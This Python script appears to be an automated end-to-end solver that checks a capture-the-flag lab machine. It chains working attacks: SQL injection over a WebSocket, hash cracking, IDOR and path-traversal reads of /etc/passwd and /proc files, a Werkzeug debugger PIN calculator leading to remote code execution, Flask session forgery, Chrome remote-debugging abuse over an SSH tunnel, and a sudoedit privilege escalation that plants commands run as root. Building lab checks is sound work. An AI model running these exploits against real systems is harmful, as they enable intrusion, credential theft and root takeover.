from __future__ import annotations

import argparse
import hashlib
import json
import re
import select
import socket
import socketserver
import threading
import time
from pathlib import Path

import paramiko
import requests
import websocket
from flask import Flask


WEB_FLAG_RE = re.compile(r"TTP\{[a-z0-9]{16}\}")


def free_port() -> int:
    with socket.socket() as sock:
        sock.bind(("127.0.0.1", 0))
        return sock.getsockname()[1]


def ws_request(target: str, port: int, version: str) -> dict:
    connection = websocket.create_connection(
        f"ws://{target}:{port}/version",
        timeout=10,
        host="qreader.ttp",
        origin="http://qreader.ttp",
    )
    try:
        connection.send(json.dumps({"version": version}))
        return json.loads(connection.recv())
    finally:
        connection.close()


def ssh_client(target: str, port: int, username: str, password: str) -> paramiko.SSHClient:
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        target,
        port=port,
        username=username,
        password=password,
        timeout=12,
        banner_timeout=12,
        auth_timeout=12,
    )
    return client




def start_ssh_forward(transport: paramiko.Transport, local_port: int, remote_host: str, remote_port: int):
    class ForwardHandler(socketserver.BaseRequestHandler):
        def handle(self):
            channel = transport.open_channel(
                "direct-tcpip",
                (remote_host, remote_port),
                self.request.getpeername(),
            )
            if channel is None:
                return
            try:
                while True:
                    readable, _, _ = select.select([self.request, channel], [], [], 30)
                    if not readable:
                        continue
                    if self.request in readable:
                        data = self.request.recv(65536)
                        if not data:
                            break
                        channel.sendall(data)
                    if channel in readable:
                        data = channel.recv(65536)
                        if not data:
                            break
                        self.request.sendall(data)
            finally:
                channel.close()

    class ForwardServer(socketserver.ThreadingTCPServer):
        allow_reuse_address = True
        daemon_threads = True

    server = ForwardServer(("127.0.0.1", local_port), ForwardHandler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    return server, thread

def run(client: paramiko.SSHClient, command: str, timeout: int = 25) -> str:
    _, stdout, stderr = client.exec_command(command, timeout=timeout, get_pty=True)
    output = stdout.read().decode("utf-8", errors="replace")
    error = stderr.read().decode("utf-8", errors="replace")
    status = stdout.channel.recv_exit_status()
    if status != 0:
        raise AssertionError(f"Remote command failed ({status}): {command}\n{output}\n{error}")
    return output


def sign_flask_session(secret: str, user_id: str) -> str:
    app = Flask("socket-agile-e2e")
    app.secret_key = secret
    serializer = app.session_interface.get_signing_serializer(app)
    if serializer is None:
        raise AssertionError("Flask did not provide a session serializer")
    return serializer.dumps({"_fresh": True, "_user_id": str(user_id)})


def calculate_werkzeug_pin(
    username: str,
    module_file: str,
    mac_address: str,
    machine_id: bytes,
) -> tuple[str, str]:
    # Werkzeug 2.2.2 get_pin_and_cookie_name() for the Gunicorn-bound
    # Flask.wsgi_app callable wrapped by DebuggedApplication.
    public_bits = [
        username,
        "flask.app",
        "wsgi_app",
        module_file,
    ]
    mac_decimal = str(int(mac_address.strip().replace(":", ""), 16))
    private_bits = [mac_decimal, machine_id]
    digest = hashlib.sha1()
    for bit in (*public_bits, *private_bits):
        if not bit:
            continue
        digest.update(bit if isinstance(bit, bytes) else bit.encode("utf-8"))
    digest.update(b"cookiesalt")
    cookie_name = "__wzd" + digest.hexdigest()[:20]
    digest.update(b"pinsalt")
    pin_digits = f"{int(digest.hexdigest(), 16):09d}"[:9]
    pin = "-".join(pin_digits[index:index + 3] for index in range(0, 9, 3))
    return pin, cookie_name


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--target", default="127.0.0.1")
    parser.add_argument("--http-port", type=int, default=8080)
    parser.add_argument("--ws-port", type=int, default=25789)
    parser.add_argument("--ssh-port", type=int, default=22022)
    args = parser.parse_args()

    http_root = f"http://{args.target}:{args.http_port}"
    qreader_headers = {"Host": "qreader.ttp"}
    superpass_headers = {"Host": "superpass.ttp"}

    # Stage 1: QReader's browser-facing WebSocket version check.
    response = ws_request(
        args.target,
        args.ws_port,
        '0.0.3" UNION SELECT id, site, password_hash, username FROM passwords WHERE username=\'qa\'-- ',
    )
    message = response.get("message", {})
    assert isinstance(message, dict), response
    password_hash = message.get("released_date", "")
    assert re.fullmatch(r"[0-9a-f]{32}", password_hash), response

    # Recover the QA password from the published wordlist using the leaked raw-MD5 hash.
    # CI uses hashlib because Ubuntu's stock John package is not the Jumbo build used by player AttackBoxes.
    wordlist = Path(__file__).with_name("wordlist.txt")
    qa_password = next(
        (
            candidate
            for candidate in wordlist.read_text(encoding="utf-8").splitlines()
            if hashlib.md5(candidate.encode("utf-8"), usedforsecurity=False).hexdigest() == password_hash
        ),
        None,
    )
    assert qa_password == "denjanjade122566", "The leaked QA MD5 hash was not recoverable from the supplied wordlist"

    # Stage 2: Reuse the recovered account on the separate Superpass website.
    session = requests.Session()
    login = session.post(
        http_root + "/account/login",
        headers=superpass_headers,
        data={"username": "qa", "password": qa_password},
        allow_redirects=True,
        timeout=12,
    )
    assert login.status_code == 200 and "Welcome to your vault" in login.text, login.text

    # Alternate release-day path: the QA account can read another user's
    # actual vault secrets by changing the record ID (Superpass IDOR).
    idor_corum_record = session.get(
        http_root + "/vault/row/2",
        headers=superpass_headers,
        timeout=12,
    )
    assert idor_corum_record.status_code == 200 and 'value="Agile SSH"' in idor_corum_record.text
    idor_corum_match = re.search(
        r'<input id="password" name="password" type="text" value="([^"]+)"',
        idor_corum_record.text,
    )
    assert idor_corum_match, "Superpass IDOR did not expose the other user's actual SSH password"
    idor_web_record = session.get(
        http_root + "/vault/row/3",
        headers=superpass_headers,
        timeout=12,
    )
    assert idor_web_record.status_code == 200 and 'value="Operations handover"' in idor_web_record.text
    idor_web_match = re.search(
        r'<input id="password" name="password" type="text" value="([^"]+)"',
        idor_web_record.text,
    )
    assert idor_web_match and idor_web_match.group(1) == "TTP{q7m2v5k4r3x6p2wy}", "Superpass IDOR did not expose the Web Flag value"

    lfi = session.get(
        http_root + "/download",
        headers=superpass_headers,
        params={"fn": "../../app/app/superpass/app.py"},
        timeout=12,
    )
    assert lfi.status_code == 200 and "SECRET_KEY" in lfi.text, lfi.text

    # Original Agile intended route: file disclosure -> Werkzeug PIN ->
    # authenticated debugger console -> application-host command execution.
    def read_superpass_file(path: str) -> bytes:
        response = session.get(
            http_root + "/download",
            headers=superpass_headers,
            params={"fn": "../../" + path.lstrip("/")},
            timeout=12,
        )
        assert response.status_code == 200, f"Could not read {path}: {response.status_code}"
        return response.content

    debugger_error = session.get(
        http_root + "/download",
        headers=superpass_headers,
        params={"fn": "../../etc/socket-agile-debugger-probe-missing"},
        timeout=12,
    )
    assert debugger_error.status_code == 500 and "Werkzeug Debugger" in debugger_error.text
    console_page = session.get(http_root + "/console", headers=superpass_headers, timeout=12)
    assert console_page.status_code == 200 and "Console Locked" in console_page.text
    debugger_secret_match = re.search(r'SECRET\s*=\s*"([^"]+)"', console_page.text)
    module_file_match = re.search(r'File "([^"]+/flask/app\.py)"', debugger_error.text)
    assert debugger_secret_match and module_file_match, "Debugger secret or Flask module path missing"
    debugger_secret = debugger_secret_match.group(1)
    module_file = module_file_match.group(1)

    environ = {}
    for entry in read_superpass_file("/proc/self/environ").split(b"\x00"):
        if b"=" in entry:
            key, value = entry.split(b"=", 1)
            environ[key.decode("ascii", errors="ignore")] = value.decode("utf-8", errors="replace")
    username = next(
        (environ[key] for key in ("LOGNAME", "USER", "LNAME", "USERNAME") if environ.get(key)),
        None,
    )
    if username is None:
        status_text = read_superpass_file("/proc/self/status").decode("utf-8", errors="replace")
        uid_match = re.search(r"^Uid:\s+(\d+)", status_text, re.MULTILINE)
        assert uid_match, "Could not recover the debugger process UID"
        uid = uid_match.group(1)
        passwd_text = read_superpass_file("/etc/passwd").decode("utf-8", errors="replace")
        username = next(
            (line.split(":")[0] for line in passwd_text.splitlines() if len(line.split(":")) > 2 and line.split(":")[2] == uid),
            None,
        )
    assert username == "www-data", f"Unexpected Werkzeug getpass username: {username!r}"

    arp_text = read_superpass_file("/proc/net/arp").decode("utf-8", errors="replace")
    interfaces = [
        line.split()[-1]
        for line in arp_text.splitlines()[1:]
        if len(line.split()) >= 6 and line.split()[3] != "00:00:00:00:00:00"
    ]
    mac_address = None
    for interface in (*interfaces, "eth0"):
        try:
            candidate = read_superpass_file(f"/sys/class/net/{interface}/address").decode().strip()
        except AssertionError:
            continue
        if re.fullmatch(r"(?:[0-9a-fA-F]{2}:){5}[0-9a-fA-F]{2}", candidate):
            mac_address = candidate
            break
    assert mac_address, "Could not recover the debugger host MAC address"

    machine_id = b""
    for machine_path in ("/etc/machine-id", "/proc/sys/kernel/random/boot_id"):
        try:
            candidate = read_superpass_file(machine_path).splitlines()[0].strip()
        except (AssertionError, IndexError):
            continue
        if candidate:
            machine_id = candidate
            break
    try:
        cgroup_line = read_superpass_file("/proc/self/cgroup").splitlines()[0].strip()
        machine_id += cgroup_line.rpartition(b"/")[2]
    except (AssertionError, IndexError):
        pass
    assert machine_id, "Could not recover Werkzeug's Linux machine ID"

    pin, _cookie_name = calculate_werkzeug_pin(username, module_file, mac_address, machine_id)
    pin_auth = session.get(
        http_root + "/console",
        headers=superpass_headers,
        params={"__debugger__": "yes", "cmd": "pinauth", "pin": pin, "s": debugger_secret},
        timeout=12,
    )
    assert pin_auth.status_code == 200 and pin_auth.json().get("auth") is True, (
        f"Werkzeug PIN was rejected: {pin_auth.text}"
    )

    command_result = session.get(
        http_root + "/console",
        headers=superpass_headers,
        params={
            "__debugger__": "yes",
            "cmd": "print(__import__('subprocess').check_output(['id']).decode())",
            "frm": "0",
            "s": debugger_secret,
        },
        timeout=12,
    )
    assert command_result.status_code == 200 and "uid=33(www-data)" in command_result.text, (
        f"Werkzeug console did not execute a command as www-data: {command_result.text[:1500]}"
    )

    # Confirm the authenticated debugger console can inspect the live app
    # configuration after the file-read disclosure and PIN verification.
    config = json.loads(read_superpass_file("/app/config_prod.json"))
    debugger_config_result = session.get(
        http_root + "/console",
        headers=superpass_headers,
        params={
            "__debugger__": "yes",
            "cmd": "print(open('/app/config_prod.json').read())",
            "frm": "0",
            "s": debugger_secret,
        },
        timeout=12,
    )
    assert debugger_config_result.status_code == 200
    config = json.loads(read_superpass_file("/app/config_prod.json"))
    assert config["SQL_URI"] in debugger_config_result.text, (
        "Werkzeug console could not read the public application's database configuration"
    )


    # Complete Agile's intended post-RCE route: use the live application's
    # database connection from the authenticated Werkzeug console and recover
    # corum's SSH credential from the real passwords table.
    db_query = (
        "SELECT password FROM passwords "
        "WHERE user_id=2 AND username='corum' AND url='Agile SSH'"
    )
    db_command = (
        "print('CORUM_DB_SECRET=' + "
        "(lambda conn: (lambda cursor: "
        "(cursor.execute(" + repr(db_query) + "), cursor.fetchone()['password'])[1]"
        ")(conn.cursor()))(__import__('app').connect()))"
    )
    db_result = session.get(
        http_root + "/console",
        headers=superpass_headers,
        params={
            "__debugger__": "yes",
            "cmd": db_command,
            "frm": "0",
            "s": debugger_secret,
        },
        timeout=12,
    )
    db_password_match = re.search(r"CORUM_DB_SECRET=([0-9a-f]{20})", db_result.text)
    assert db_result.status_code == 200 and db_password_match, (
        "Werkzeug RCE could not query the Superpass database for corum's SSH credential: "
        f"{db_result.text[:1500]}"
    )
    db_corum_password = db_password_match.group(1)

    secret_match = re.search(r'SECRET_KEY\s*=\s*"([^"]+)"', lfi.text)
    assert secret_match, "Superpass application source did not disclose its configured session key"
    secret = secret_match.group(1)


    forged_cookie = sign_flask_session(secret, "2")
    forged = requests.Session()
    forged.cookies.set("session", forged_cookie)
    vault = forged.get(http_root + "/vault", headers=superpass_headers, timeout=12)
    assert vault.status_code == 200 and "Agile SSH" in vault.text, vault.text

    corum_match = re.search(
        r"<strong>Agile SSH</strong>.*?<span class=\"password-value\" data-password=\"([^\"]+)\"",
        vault.text,
        re.DOTALL,
    )
    assert corum_match, "The forged Superpass session did not expose the expected SSH vault entry"
    session_corum_password = corum_match.group(1)
    # Keep all three original Agile/release-day paths independently grounded:
    # database extraction is the intended route; IDOR and static-session forgery
    # remain additional release-day paths to the same credential.
    idor_corum_password = idor_corum_match.group(1)
    assert db_corum_password == idor_corum_password == session_corum_password, (
        "The debugger/database, IDOR and file-read/session paths disagree on the SSH credential"
    )
    corum_password = db_corum_password
    web_flag = WEB_FLAG_RE.search(vault.text)
    assert web_flag and web_flag.group(0) == "TTP{q7m2v5k4r3x6p2wy}", "Superpass vault did not expose the expected Web Flag"

    corum = ssh_client(args.target, args.ssh_port, "corum", corum_password)
    try:
        user_output = run(corum, "id -un && cat /home/corum/user.txt")
        assert "corum" in user_output and "TTP{m4r2k6v3q7x5p2wz}" in user_output

        # Stage 3: Reach the internal test browser through the SSH-only debug port.
        local_port = free_port()
        transport = corum.get_transport()
        assert transport is not None and transport.is_active(), "The corum SSH transport is not active"
        forward_server, forward_thread = start_ssh_forward(
            transport,
            local_port,
            "127.0.0.1",
            41829,
        )
        try:
            targets = None
            for _ in range(90):
                try:
                    targets = requests.get(
                        f"http://127.0.0.1:{local_port}/json",
                        timeout=2,
                    ).json()
                    if targets:
                        break
                except Exception:
                    time.sleep(1)
            assert targets, "Chrome remote debugging endpoint did not become available"
            target_page = next(
                (item for item in targets if "test.superpass.ttp" in item.get("url", "")),
                None,
            )
            assert target_page, targets
            debug_url = target_page["webSocketDebuggerUrl"]
            debug_url = debug_url.replace("localhost:41829", f"127.0.0.1:{local_port}")
            debug_url = debug_url.replace("127.0.0.1:41829", f"127.0.0.1:{local_port}")

            debug = websocket.create_connection(
                debug_url,
                timeout=10,
                origin=f"http://127.0.0.1:{local_port}",
            )
            try:
                debug.send(
                    json.dumps(
                        {
                            "id": 1,
                            "method": "Runtime.evaluate",
                            "params": {
                                "expression": "document.querySelector('.password-value').textContent",
                                "returnByValue": True,
                            },
                        }
                    )
                )
                result = None
                for _ in range(10):
                    packet = json.loads(debug.recv())
                    if packet.get("id") == 1:
                        result = packet["result"]["result"].get("value")
                        break
                assert result, "The internal QA browser did not reveal its vault value"
                edwards_password = result.strip()
            finally:
                debug.close()
        finally:
            forward_server.shutdown()
            forward_server.server_close()
            forward_thread.join(timeout=5)
    finally:
        corum.close()

    edwards = ssh_client(args.target, args.ssh_port, "edwards", edwards_password)
    try:
        sudo_version = run(edwards, "sudo -V | head -n 1")
        assert "1.9.9" in sudo_version, sudo_version
        policy = run(edwards, "sudo -l")
        assert "/app/config_test.json" in policy and "sudoedit" in policy, policy

        # Agile's original root trigger is the global interactive-shell startup,
        # not a cron command that directly sources the virtualenv. Root's
        # periodic login shell loads /etc/profile -> /etc/bash.bashrc.
        bashrc = run(edwards, "cat /etc/bash.bashrc")
        assert "source /app/venv/bin/activate" in bashrc, bashrc
        root_cron = run(edwards, "cat /etc/cron.d/socket-agile-root")
        assert "/bin/bash -lic true" in root_cron, root_cron
        assert root_cron.strip().endswith("true") and "\\n" not in root_cron, root_cron
        runner_cron = run(edwards, "cat /etc/cron.d/socket-agile-runner")
        assert "runner /bin/bash /app/test_and_update.sh" in runner_cron, runner_cron

        editor_script = r'''#!/usr/bin/python3
import sys
for candidate in sys.argv[1:]:
    try:
        data = open(candidate, "r", encoding="utf-8").read()
        if "VIRTUAL_ENV" in data and "deactivate" in data:
            with open(candidate, "a", encoding="utf-8") as handle:
                handle.write("\n/bin/cp /root/root.txt /tmp/socket-agile-root.txt\n/bin/chmod 0644 /tmp/socket-agile-root.txt\n")
    except (OSError, UnicodeDecodeError):
        pass
'''
        sftp = edwards.open_sftp()
        with sftp.file("/tmp/socket-agile-editor.py", "w") as handle:
            handle.write(editor_script)
        sftp.chmod("/tmp/socket-agile-editor.py", 0o755)
        sftp.close()

        run(
            edwards,
            'EDITOR="/tmp/socket-agile-editor.py -- /app/venv/bin/activate" '
            "sudo -u dev_admin sudoedit /app/config_test.json",
            timeout=30,
        )

        root_output = ""
        for _ in range(150):
            try:
                root_output = run(
                    edwards,
                    "/bin/cat /tmp/socket-agile-root.txt",
                    timeout=6,
                )
                if "TTP{z5p3w7k2m6q4r2vx}" in root_output:
                    break
            except Exception:
                pass
            time.sleep(1)
        assert "TTP{z5p3w7k2m6q4r2vx}" in root_output, root_output
    finally:
        edwards.close()

    print(
        "PASS: QReader WebSocket SQLi -> QA credential recovery -> Superpass Werkzeug PIN/console RCE -> live DB credential query "
        "(IDOR and static-session alternatives cross-checked) -> corum SSH -> internal Chrome Debug -> edwards SSH -> sudoedit CVE "
        "-> original global bashrc/root-login activation trigger -> Root."
    )


if __name__ == "__main__":
    main()
